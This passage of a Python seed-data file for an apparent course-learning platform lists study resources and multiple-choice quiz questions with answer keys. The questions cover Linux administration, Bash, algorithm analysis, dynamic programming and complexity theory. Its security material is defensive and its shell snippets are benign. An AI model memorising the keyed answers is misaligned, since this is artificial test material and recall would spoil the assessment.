        "external_url": "https://cs50.harvard.edu/web/2020/weeks/4/",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 45,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "title": "freeCodeCamp: Building RESTful Web APIs, Serializers, Permissions & Token Auth",
        "description": (
            "Comprehensive video course on REST endpoint design, status codes, pagination, "
            "validation, and authentication middleware."
        ),
        "external_url": "https://www.youtube.com/watch?v=tujhGdn1EMI",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 50,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "title": "OWASP Cross-Site Scripting (XSS) Prevention Cheat Sheet",
        "description": (
            "Industry-standard defense guide covering context-aware output encoding, safe DOM sinks, "
            "`HttpOnly` cookies, and Content Security Policy (`CSP`)."
        ),
        "external_url": "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 30,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "title": "OWASP Authentication Cheat Sheet: Password Hashing, Sessions & JWT Hardening",
        "description": (
            "Covers Argon2id password storage, session ID rotation, `SameSite`/`Secure` cookie "
            "attributes, and token revocation pitfalls."
        ),
        "external_url": "https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 25,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "title": "FastAPI Security Tutorial: Hands-On OAuth2 Bearer Tokens, Scopes & Password Hashing",
        "description": (
            "Interactive step-by-step backend lab building dependency-injected JWT authentication "
            "and role-checked REST endpoints."
        ),
        "external_url": "https://fastapi.tiangolo.com/tutorial/security/",
        "content_type": ContentType.EXERCISE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 40,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "title": "Mehmet İnce: Web Güvenliği 101 — SQL Injection Zafiyeti ve Parametrik Sorgular",
        "description": (
            "Web uygulamalarında SQL enjeksiyonunun kök nedenini ve parametrik sorgu (`prepared "
            "statement`) ile kesin önlenmesini anlatan Türkçe ders."
        ),
        "external_url": "https://www.youtube.com/watch?v=WtHnT73NaaQ",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 28,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "title": "Temel Web Uygulama Güvenliği: Ortam Değişkenleri, XSS, SQLi ve IDOR Savunması",
        "description": (
            "Arka uç servislerde gizli anahtar yönetimi, nesne düzeyi yetkilendirme (`IDOR`/`BOLA`) "
            "ve girdi doğrulama ilkelerini özetleyen Türkçe eğitim."
        ),
        "external_url": "https://www.youtube.com/watch?v=2NKWnea1zmA",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 22,
    },
]

QUESTIONS: list[QuestionSeed] = [
    # --- COME 311 Unit 2: come311-users-processes-systemd (6 questions; balanced with git-linux-cli A:4, B:2 -> U2 uses A:1, B:1, C:2, D:2) ---
    {
        "topic_slug": "come311-users-processes-systemd",
        "question_text": (
            "On a modern Linux server, where are salted password hashes for local user accounts "
            "stored so that unprivileged processes cannot read them?"
        ),
        "code_snippet": None,
        "option_a": "`/etc/passwd` (world-readable `0644`)",
        "option_b": "`/etc/group` (world-readable `0644`)",
        "option_c": "`/etc/shadow` (readable only by `root` / `shadow` group)",
        "option_d": "`/var/log/wtmp`",
        "correct_option": AnswerOption.C,
        "explanation": (
            "`/etc/passwd` must remain world-readable so tools like `ls -l` can map numeric UIDs "
            "to usernames (`x` placeholder in field 2), while salted password hashes live in "
            "restricted `/etc/shadow`."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "question_text": (
            "Which POSIX signal asks a daemon to terminate gracefully (allowing cleanup handlers "
            "to flush buffers) as opposed to immediately killing it inside the kernel?"
        ),
        "code_snippet": None,
        "option_a": "`SIGKILL` (`9`) is catchable; `SIGTERM` (`15`) cannot be caught",
        "option_b": "`SIGSTOP` (`19`) asks the process to flush files and exit `0`",
        "option_c": "`SIGSEGV` (`11`) reloads configuration files without stopping",
        "option_d": "`SIGTERM` (`15`) can be caught for graceful shutdown; `SIGKILL` (`9`) cannot be caught or ignored",
        "correct_option": AnswerOption.D,
        "explanation": (
            "`kill <pid>` (and `systemctl stop` initially) sends `SIGTERM` (`15`) so the process "
            "can close sockets and clean up; `SIGKILL` (`9`) is enforced directly by the kernel "
            "without invoking user-space signal handlers."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "question_text": (
            "A shared directory `/srv/team` has mode `2770` (`drwxrws---`) owned by `root:devs`, "
            "while `/tmp` has mode `1777` (`drwxrwxrwt`). What do the leading `2` (`setgid`) on a "
            "directory and leading `1` (`sticky bit`) on `/tmp` enforce?"
        ),
        "code_snippet": (
            "drwxrws---  2 root devs 4096 Nov 12 09:00 /srv/team\n"
            "drwxrwxrwt 14 root root 4096 Nov 12 09:05 /tmp"
        ),
        "option_a": (
            "`setgid` (`2`) makes new files inside `/srv/team` inherit group `devs`; the sticky "
            "bit (`1`) on `/tmp` lets only a file's owner, directory owner, or `root` delete/rename it"
        ),
        "option_b": (
            "`setgid` (`2`) runs scripts in `/srv/team` as `root`; the sticky bit (`1`) pins files in RAM"
        ),
        "option_c": (
            "`setgid` (`2`) blocks file deletion; the sticky bit (`1`) inherits the `root` group"
        ),
        "option_d": (
            "Both bits only affect executable ELF binaries and have no effect on directories"
        ),
        "correct_option": AnswerOption.A,
        "explanation": (
            "On directories, `setgid` (`2000`) ensures newly created files/subdirectories inherit "
            "the directory's group (`devs`) for collaboration, while the sticky bit (`1000`, `+t`) "
            "prevents users from deleting each other's files in world-writable `/tmp`."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "question_text": (
            "If a Linux shell session sets `umask 0027`, what default octal permissions are "
            "assigned to a newly created regular file (base `0666`) and directory (base `0777`)?"
        ),
        "code_snippet": "umask 0027",
        "option_a": "File `0750`, directory `0750`",
        "option_b": "File `0640` (`rw-r-----`), directory `0750` (`rwxr-x---`)",
        "option_c": "File `0664`, directory `0775`",
        "option_d": "File `0600`, directory `0700`",
        "correct_option": AnswerOption.B,
        "explanation": (
            "Effective mode is `base & ~umask` (not executable by default for regular files): "
            "file `0666 & ~0027 = 0640` (`rw-r-----`), and directory `0777 & ~0027 = 0750` "
            "(`rwxr-x---`)."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "question_text": (
            "Examine the `systemd` unit snippet below. What is the difference between `Wants=` and "
            "`After=` when `learnpath-api.service` starts?"
        ),
        "code_snippet": (
            "[Unit]\n"
            "Description=LearnPath FastAPI Service\n"
            "Wants=postgresql.service\n"
            "After=network-online.target postgresql.service\n"
            "\n"
            "[Service]\n"
            "User=learnpath\n"
            "ExecStart=/opt/learnpath/.venv/bin/uvicorn app.main:app\n"
            "Restart=on-failure"
        ),
        "option_a": "`After=` automatically pulls in and starts `postgresql.service` even without `Wants=`",
        "option_b": "`Wants=` aborts `learnpath-api.service` if `postgresql.service` fails (identical to `BindsTo=`)",
        "option_c": (
            "`Wants=` expresses a weak activation dependency (without failing `learnpath-api` if "
            "`postgresql` fails), while `After=` strictly controls start ordering when both start"
        ),
        "option_d": "`Wants=` sets start order and `After=` sets stop order only",
        "correct_option": AnswerOption.C,
        "explanation": (
            "In `systemd`, requirement dependencies (`Wants=`, `Requires=`) are orthogonal to "
            "ordering dependencies (`After=`, `Before=`): `Wants=` asks systemd to start "
            "`postgresql.service` without hard-failing on error (unlike `Requires=`), and `After=` "
            "waits for it to finish starting first."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "question_text": (
            "In `ps aux` output, a child process appears in state `Z` (`<defunct>`). Why does "
            "`kill -9 <zombie_pid>` NOT remove the zombie entry from the process table?"
        ),
        "code_snippet": "learnpa+  4182  0.0  0.0      0     0 ?   Z   10:14   0:00 [worker] <defunct>",
        "option_a": "Because processes in state `Z` are blocked in uninterruptible disk I/O (`D` state)",
        "option_b": "Because `SIGKILL` only works on thread group leaders, not child processes",
        "option_c": "Because `/proc` caches exited PIDs for 60 seconds regardless of `wait()`",
        "option_d": (
            "Because a zombie has already terminated and released its memory; its task-table slot "
            "persists until its parent calls `wait()`/`waitpid()` (or the parent exits and PID 1 reaps it)"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "A zombie (`Z`) is already dead, so signals have no effect on it; the kernel retains "
            "only its exit status in the process table until the parent reaps it via `wait()` (or "
            "if the parent is terminated/reloaded, `systemd` PID 1 adopts and reaps it)."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    # --- COME 311 Unit 3: come311-bash-networking-storage (6 questions; U3 uses A:0, B:1, C:2, D:3 -> total COME 311 = A:5, B:4, C:4, D:5) ---
    {
        "topic_slug": "come311-bash-networking-storage",
        "question_text": (
            "When does the `cron` schedule expression below execute `/usr/local/bin/backup.sh`?"
        ),
        "code_snippet": "30 2 * * 1-5 /usr/local/bin/backup.sh",
        "option_a": "Every 30 minutes past hour 2 on the 1st through 5th days of the month",
        "option_b": "At 02:30 AM every Monday through Friday",
        "option_c": "At 02:00 AM and 02:30 AM every day of January through May",
        "option_d": "30 seconds after 02:00 PM on weekends",
        "correct_option": AnswerOption.B,
        "explanation": (
            "Standard 5-field `crontab` order is `minute hour day-of-month month day-of-week`: "
            "`30` = minute 30, `2` = 02:00 hour, `* *` = every day/month, and `1-5` = Monday to Friday."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "question_text": (
            "Which modern `iproute2` / socket utility command lists all listening TCP and UDP "
            "sockets along with numeric port numbers and owning process names/PIDs?"
        ),
        "code_snippet": None,
        "option_a": "`ip route show table main`",
        "option_b": "`ping -c 4 127.0.0.1`",
        "option_c": "`ss -tulnp`",
        "option_d": "`chmod -R 755 /etc/network`",
        "correct_option": AnswerOption.C,
        "explanation": (
            "`ss` replaces deprecated `netstat`: `-t` (TCP), `-u` (UDP), `-l` (listening), "
            "`-n` (numeric ports without DNS lookup), and `-p` (owning process/PID)."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "question_text": (
            "Why do production Bash maintenance scripts begin with `set -euo pipefail`?"
        ),
        "code_snippet": (
            "#!/usr/bin/env bash\n"
            "set -euo pipefail\n"
            "pg_dump learnpath | gzip > /backups/db.sql.gz"
        ),
        "option_a": "It runs every pipeline stage in parallel across all CPU cores",
        "option_b": "It disables file globbing and runs commands in dry-run trace mode (`-x`)",
        "option_c": (
            "`-e` exits on unchecked command failure, `-u` errors on unset variables, and "
            "`-o pipefail` fails a pipeline if ANY upstream command (like `pg_dump`) fails"
        ),
        "option_d": "It grants temporary `root` privileges when writing to `/backups`",
        "correct_option": AnswerOption.C,
        "explanation": (
            "Without `-o pipefail`, `pg_dump ... | gzip` returns `0` if `gzip` succeeds on empty "
            "input even when `pg_dump` failed! Combining `-e`, `-u`, and `-o pipefail` prevents "
            "silent partial-failure and unset-variable disasters."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "question_text": (
            "Why is mounting block devices by `UUID=...` in `/etc/fstab` strongly preferred over "
            "kernel device paths like `/dev/sdb1` on multi-disk Linux servers?"
        ),
        "code_snippet": "UUID=8f3c2a10-4b9d-4e71-9c22-11a8f0e72b91  /data  ext4  defaults,nofail  0  2",
        "option_a": "`/dev/sdX` paths do not support `ext4` journaling",
        "option_b": "`UUID=` automatically encrypts the partition with LUKS at boot",
        "option_c": "`/dev/sdX` mounts are read-only unless `UUID=` is used",
        "option_d": (
            "Kernel `/dev/sdX` enumeration order can change across reboots or disk hot-swaps, "
            "whereas the filesystem `UUID` stored in the superblock uniquely identifies the volume"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "Controller probing order is non-deterministic when disks are added or replaced, so "
            "`/dev/sdb1` can become `/dev/sdc1`; filesystem `UUID`s remain tied to the exact "
            "formatted volume, and `nofail` prevents boot hang if an auxiliary disk is absent."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "question_text": (
            "On a Linux server, `df -h /var` reports `42%` free disk space, yet creating any new "
            "file in `/var/spool/app` fails with `No space left on device` (`ENOSPC`). Which "
            "condition and diagnostic command explain this?"
        ),
        "code_snippet": (
            "Filesystem      Size  Used Avail Use% Mounted on\n"
            "/dev/nvme0n1p2   50G   29G   21G  58% /var"
        ),
        "option_a": "Swap space is full; check with `free -m`",
        "option_b": "The ARP cache overflowed; check with `ip neigh`",
        "option_c": "Systemd masked the filesystem; check with `systemctl list-timers`",
        "option_d": (
            "The `ext4` filesystem exhausted its fixed inode table due to millions of tiny files; "
            "verify `IUse% = 100%` with `df -i /var`"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "Every file requires one inode regardless of byte size; millions of tiny session/queue "
            "files can exhaust `ext4` inodes (`df -i` shows `100%` `IUse%`) while gigabytes of "
            "data blocks remain free."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "question_text": (
            "A variable `target` holds `\"my report.pdf\"`. Compare Case 1 (unquoted expansion) "
            "versus Case 2 (double-quoted expansion) in the Bash snippet below:"
        ),
        "code_snippet": (
            'target="my report.pdf"\n'
            '# Case 1: rm -- $target\n'
            '# Case 2: rm -- "$target"'
        ),
        "option_a": "Both commands pass a single argument `my report.pdf` to `rm`",
        "option_b": "Case 1 deletes `my report.pdf`, whereas Case 2 deletes a file literally named `\"my report.pdf\"`",
        "option_c": "Bash refuses to expand unquoted variables containing spaces under POSIX defaults",
        "option_d": (
            "Case 1 undergoes word splitting (and pathname globbing), passing TWO separate "
            "arguments (`my` and `report.pdf`) to `rm`, whereas Case 2 preserves it as one argument"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "After parameter expansion, unquoted variables undergo `IFS` word splitting and "
            "globbing, turning `my report.pdf` into two distinct `argv` entries; double-quoting "
            "in Case 2 suppresses word splitting and globbing."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    # --- COME 355 Unit 1: come355-asymptotics-divide-conquer (6 questions: A:2, B:1, C:2, D:1) ---
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "question_text": (
            "What is the tight asymptotic bound for the divide-and-conquer recurrence "
            "`T(n) = 4 T(n/2) + n`?"
        ),
        "code_snippet": "T(n) = 4 * T(n / 2) + n,   T(1) = 1",
        "option_a": "`Theta(n^2)`",
        "option_b": "`Theta(n log n)`",
        "option_c": "`Theta(n^2 log n)`",
        "option_d": "`Theta(n)`",
        "correct_option": AnswerOption.A,
        "explanation": (
            "Here `a = 4`, `b = 2`, so `n^(log_b a) = n^(log_2 4) = n^2`. Since `f(n) = n = "
            "O(n^(2 - 1))`, Master Theorem Case 1 applies and leaves dominate: `T(n) = Theta(n^2)`."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "question_text": (
            "Which formal relationship holds between `f(n) = 3n^2 + 10n log n` and `g(n) = n^2`?"
        ),
        "code_snippet": None,
        "option_a": "`f(n) = o(g(n))` (strictly smaller order)",
        "option_b": "`f(n) = Theta(g(n))` because `n log n` is asymptotically dominated by `n^2`",
        "option_c": "`f(n) = omega(g(n))` because `10n log n` grows faster than `n^2`",
        "option_d": "`f(n)` and `g(n)` are asymptotically incomparable",
        "correct_option": AnswerOption.B,
        "explanation": (
            "Since `lim_(n->inf) (3n^2 + 10n log n) / n^2 = 3` (a positive finite constant), "
            "`n^2 <= f(n) <= 13n^2` for all `n >= 2`, proving `f(n) = Theta(n^2)`."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "question_text": (
            "Karatsuba's divide-and-conquer integer multiplication reduces multiplying two `n`-bit "
            "integers from `4` half-size multiplications to `3` half-size multiplications plus "
            "`Theta(n)` additions. What is its asymptotic time complexity?"
        ),
        "code_snippet": "T(n) = 3 * T(n / 2) + Theta(n)",
        "option_a": "`Theta(n^2)`",
        "option_b": "`Theta(n log n)`",
        "option_c": "`Theta(n^(log_2 3))` (approximately `Theta(n^1.585)`)",
        "option_d": "`Theta(n^1.5 log n)`",
        "correct_option": AnswerOption.C,
        "explanation": (
            "With `a = 3` and `b = 2`, `n^(log_2 3) ≈ n^1.585` polynomially dominates `f(n) = Theta(n)`, "
            "giving Master Theorem Case 1: `Theta(n^(log_2 3))`, strictly faster than grade-school `Theta(n^2)`."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "question_text": (
            "What is the tight asymptotic solution to the recurrence `T(n) = 2 T(n/2) + n log n` "
            "(for `n` a power of `2`), and why does standard 3-case Master Theorem require care?"
        ),
        "code_snippet": "T(n) = 2 * T(n / 2) + n * log2(n)",
        "option_a": "`Theta(n log n)` by Master Theorem Case 2",
        "option_b": "`Theta(n^2)` by Master Theorem Case 3",
        "option_c": "`Theta(n (log n)^2)` via recursion tree / extended Case 2 (`log_2 n` levels summing `n * k`)",
        "option_d": "`Theta(n log log n)`",
        "correct_option": AnswerOption.C,
        "explanation": (
            "`n^(log_2 2) = n`, so `f(n) = n log n` is larger than `n` by only a logarithmic factor "
            "(not polynomially larger `n^(1 + eps)` as Case 3 requires). Across `L = log_2 n` levels, "
            "level `i` does `2^i * (n/2^i) log_2(n/2^i) = n(L - i)` work, summing to `Theta(n (log n)^2)`."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "question_text": (
            "A binary counter of `k` bits starts at `0` and undergoes `n` `INCREMENT` operations, "
            "where flipping `t` bits costs `t`. Using potential `Phi = (number of 1-bits in the counter)`, "
            "what is the amortized cost of one `INCREMENT`?"
        ),
        "code_snippet": (
            "# If INCREMENT resets t trailing 1s to 0 and sets one 0 to 1:\n"
            "# actual_cost = t + 1\n"
            "# delta_Phi   = 1 - t"
        ),
        "option_a": "`2` (so `n` increments cost at most `2n = O(n)` total bit flips, not `O(n k)`)",
        "option_b": "`k` per operation",
        "option_c": "`log_2 n` per operation",
        "option_d": "`t + 1` amortized",
        "correct_option": AnswerOption.A,
        "explanation": (
            "Amortized cost is `c_hat = actual + delta_Phi = (t + 1) + (1 - t) = 2` (at most `2` "
            "even on overflow when no `0` is set to `1`). Since `Phi_n >= Phi_0 = 0`, total actual "
            "flips over `n` increments never exceed `2n`."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "question_text": (
            "Why does the deterministic Median-of-Medians (`Blum-Floyd-Pratt-Rivest-Tarjan`) "
            "selection algorithm partition elements into groups of `5` instead of groups of `3`?"
        ),
        "code_snippet": (
            "# Groups of 5: T(n) <= T(n/5) + T(7n/10) + O(n)\n"
            "# Groups of 3: T(n) <= T(n/3) + T(2n/3)  + O(n)"
        ),
        "option_a": "Groups of `3` require quadratic space for median finding",
        "option_b": "Groups of `3` cannot guarantee any constant fraction of elements on either side of the pivot",
        "option_c": "Groups of `5` sort faster in hardware registers than groups of `3`",
        "option_d": (
            "With groups of `5`, `1/5 + 7/10 = 9/10 < 1` so geometrically shrinking recursion levels "
            "sum to `O(n)`, whereas groups of `3` give `1/3 + 2/3 = 1` (`Theta(n log n)`)"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "By Akra-Bazzi / recursion-tree summation, `T(n) <= T(alpha n) + T(beta n) + c n` is "
            "linear `O(n)` if and only if `alpha + beta < 1`; groups of `5` achieve `0.2 + 0.7 = 0.9 < 1`, "
            "whereas groups of `3` yield `1/3 + 2/3 = 1` (`O(n log n)`)."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    # --- COME 355 Unit 2: come355-dynamic-programming-greedy (6 questions: A:1, B:2, C:1, D:2) ---
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "question_text": (
            "Why does a greedy strategy sorted by value-to-weight ratio `v_i / w_i` solve "
            "**Fractional Knapsack** optimally, yet fail on **0/1 Knapsack**?"
        ),
        "code_snippet": (
            "Capacity W = 50\n"
            "Item 1: weight = 10, value = 60  (ratio 6.0)\n"
            "Item 2: weight = 20, value = 100 (ratio 5.0)\n"
            "Item 3: weight = 30, value = 120 (ratio 4.0)"
        ),
        "option_a": "Because 0/1 Knapsack lacks optimal substructure",
        "option_b": (
            "In 0/1 Knapsack items are indivisible, so taking Item 1 + Item 2 (`160`, leaving `20` "
            "unused capacity) misses Item 2 + Item 3 (`220` at full `W = 50`)"
        ),
        "option_c": "Because Fractional Knapsack requires `O(n * W)` dynamic programming",
        "option_d": "Because ratios `v_i / w_i` can only be compared when weights are powers of `2`",
        "correct_option": AnswerOption.B,
        "explanation": (
            "With fractions allowed, taking `10 + 20 + (20/30)*120 = 240` fills the bag completely; "
            "with indivisible 0/1 items, greedy leaves wasted capacity (`160`), whereas `O(n W)` "
            "DP finds `{Item 2, Item 3} = 220`."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "question_text": (
            "In the Activity Selection problem (`n` intervals `[s_i, f_i)` competing for one room), "
            "which greedy rule always selects a maximum-cardinality subset of mutually compatible activities?"
        ),
        "code_snippet": None,
        "option_a": "Repeatedly pick the compatible activity with the **earliest finish time** `f_i`",
        "option_b": "Repeatedly pick the compatible activity with the shortest duration `f_i - s_i`",
        "option_c": "Repeatedly pick the compatible activity with the earliest start time `s_i`",
        "option_d": "Repeatedly pick the compatible activity with the fewest overlaps",
        "correct_option": AnswerOption.A,
        "explanation": (
            "By an exchange argument, replacing the first activity in any optimal schedule with the "
            "earliest-finishing activity `a_1` frees the resource at least as early, preserving "
            "compatibility with all remaining optimal choices in `O(n log n)` time."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "question_text": (
            "What is the length of the Longest Common Subsequence (`LCS`) between `X = \"ABCBDAB\"` "
            "and `Y = \"BDCABA\"`?"
        ),
        "code_snippet": (
            'X = "ABCBDAB"\n'
            'Y = "BDCABA"\n'
            "# dp[i][j] = dp[i-1][j-1] + 1 if X[i] == Y[j] else max(dp[i-1][j], dp[i][j-1])"
        ),
        "option_a": "`3`",
        "option_b": "`5`",
        "option_c": "`4` (for example `\"BCBA\"`, `\"BDAB\"`, or `\"BCAB\"`)",
        "option_d": "`6`",
        "correct_option": AnswerOption.C,
        "explanation": (
            "`\"BCBA\"` (`X[2,3,5,6]` and `Y[1,3,5,6]`) and `\"BDAB\"` (`X[2,5,6,7]` and `Y[1,2,4,5]`) "
            "have length `4`, and evaluating the `7 x 6` DP table confirms no common subsequence of "
            "length `5` exists."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "question_text": (
            "What is the minimum number of scalar multiplications needed to multiply the matrix "
            "chain `A_1 (10 x 30)`, `A_2 (30 x 5)`, and `A_3 (5 x 60)`?"
        ),
        "code_snippet": (
            "Dimensions: p = [10, 30, 5, 60]\n"
            "Option 1: (A1 * A2) * A3\n"
            "Option 2: A1 * (A2 * A3)"
        ),
        "option_a": "`27,000` using `A_1 * (A_2 * A_3)`",
        "option_b": "`9,000` using `(A_1 * A_2) * A_3`",
        "option_c": "`1,500`",
        "option_d": "`4,500` using `(A_1 * A_2) * A_3` (`10*30*5 + 10*5*60 = 1,500 + 3,000`)",
        "correct_option": AnswerOption.D,
        "explanation": (
            "`(A_1 A_2)` produces a `10 x 5` intermediate matrix at cost `10*30*5 = 1,500`, then "
            "multiplying `(10 x 5)` by `(5 x 60)` costs `3,000` -> `4,500` total, `6x` faster than "
            "`A_1 (A_2 A_3) = 30*5*60 + 10*30*60 = 27,000`."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "question_text": (
            "When optimizing 0/1 Knapsack from `O(n W)` space (`dp[i][w]`) down to a single 1D array "
            "`dp[w]` of size `W + 1`, why MUST the inner capacity loop iterate **downward** "
            "(`for w in range(W, weight_i - 1, -1)`) instead of upward?"
        ),
        "code_snippet": (
            "for weight_i, value_i in items:\n"
            "    for w in range(W, weight_i - 1, -1):\n"
            "        dp[w] = max(dp[w], dp[w - weight_i] + value_i)"
        ),
        "option_a": "Downward iteration reduces time complexity from `O(n W)` to `O(n log W)`",
        "option_b": (
            "Iterating upward overwrites `dp[w - weight_i]` in the SAME item pass, inadvertently "
            "allowing item `i` to be selected multiple times (solving Unbounded Knapsack instead of 0/1)"
        ),
        "option_c": "Python negative step ranges allocate zero heap integers",
        "option_d": "Upward iteration misses the base case `dp[0] = 0`",
        "correct_option": AnswerOption.B,
        "explanation": (
            "In 0/1 Knapsack, `dp_new[w]` depends on `dp_prev[w - weight_i]` from the previous "
            "row `i - 1`. Scanning `w` from `W` down to `weight_i` guarantees `dp[w - weight_i]` "
            "still holds row `i - 1`, whereas scanning upward reuses updated row-`i` values."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "question_text": (
            "Why is `0/1 Knapsack` DP (`O(n W)`, where `W` is the numeric capacity) classified as "
            "**pseudo-polynomial** time rather than polynomial time in the formal input size?"
        ),
        "code_snippet": None,
        "option_a": "Because DP uses randomization to pick item orderings",
        "option_b": "Because `O(n W)` only works when `W <= n`",
        "option_c": "Because `n` itself is exponential in the number of items",
        "option_d": (
            "Because the integer `W` is encoded in `b = Theta(log_2 W)` bits, so `W = Theta(2^b)` "
            "is exponential in the bit-length of the input"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "Complexity classes measure runtime as a function of the encoded bit-length of the "
            "input: encoding `W` takes `b = floor(log_2 W) + 1` bits, making `O(n W) = O(n * 2^b)` "
            "exponential in `b` when `W` is large (e.g., `W = 10^15`)."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    # --- COME 355 Unit 3: come355-network-flow-string-np (6 questions: A:2, B:1, C:1, D:2 -> total COME 355 = A:5, B:4, C:4, D:5) ---
    {
        "topic_slug": "come355-network-flow-string-np",
        "question_text": (
            "By the **Max-Flow Min-Cut Theorem**, the maximum `s`–`t` flow value in a flow network "
            "is always equal to:"
        ),
        "code_snippet": None,
        "option_a": "The minimum capacity over all `s`–`t` cuts `(S, T)` with `s in S` and `t in T`",
        "option_b": "The sum of capacities of all edges in the graph",
        "option_c": "The shortest-path distance from `s` to `t`",
        "option_d": "The maximum single-edge capacity leaving `s`",
        "correct_option": AnswerOption.A,
        "explanation": (
            "Ford-Fulkerson terminates when no `s`–`t` augmenting path remains in the residual "
            "graph `G_f`; the reachable set `S` from `s` in `G_f` defines an `s`–`t` cut whose "
            "forward capacity equals the exact flow value."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "question_text": (
            "Which statement accurately characterizes a decision problem `L` belonging to class `NP`?"
        ),
        "code_snippet": None,
        "option_a": "`L` stands for 'Not Polynomial' and cannot be solved in polynomial time",
        "option_b": (
            "Every `'yes'` instance `x in L` has a polynomial-size certificate `y` that a "
            "deterministic algorithm can **verify** in polynomial time"
        ),
        "option_c": "`L` requires exponential space on a deterministic Turing machine",
        "option_d": "Every problem in `NP` is `NP`-complete",
        "correct_option": AnswerOption.B,
        "explanation": (
            "`NP` stands for *Nondeterministic Polynomial time* — equivalently, problems whose "
            "`'yes'` solutions admit polynomial-time deterministic verification (`P` is a subset of `NP`)."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "question_text": (
            "In Knuth-Morris-Pratt (`KMP`) string matching, what is the prefix-function (`pi` / LPS) "
            "array for pattern `P = \"ABABACA\"`?"
        ),
        "code_snippet": (
            'P = "A B A B A C A"\n'
            "# pi[i] = length of longest proper prefix of P[0..i] that is also a suffix of P[0..i]"
        ),
        "option_a": "`[0, 1, 2, 3, 4, 0, 1]`",
        "option_b": "`[0, 0, 1, 1, 2, 0, 1]`",
        "option_c": "`[0, 0, 1, 2, 3, 0, 1]`",
        "option_d": "`[1, 0, 1, 2, 3, 0, 1]`",
        "correct_option": AnswerOption.C,
        "explanation": (
            "`\"A\" -> 0`, `\"AB\" -> 0`, `\"ABA\" -> 1` (`\"A\"`), `\"ABAB\" -> 2` (`\"AB\"`), "
            "`\"ABABA\" -> 3` (`\"ABA\"`), `\"ABABAC\" -> 0`, and `\"ABABACA\" -> 1` (`\"A\"`), "
            "yielding `[0, 0, 1, 2, 3, 0, 1]`."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
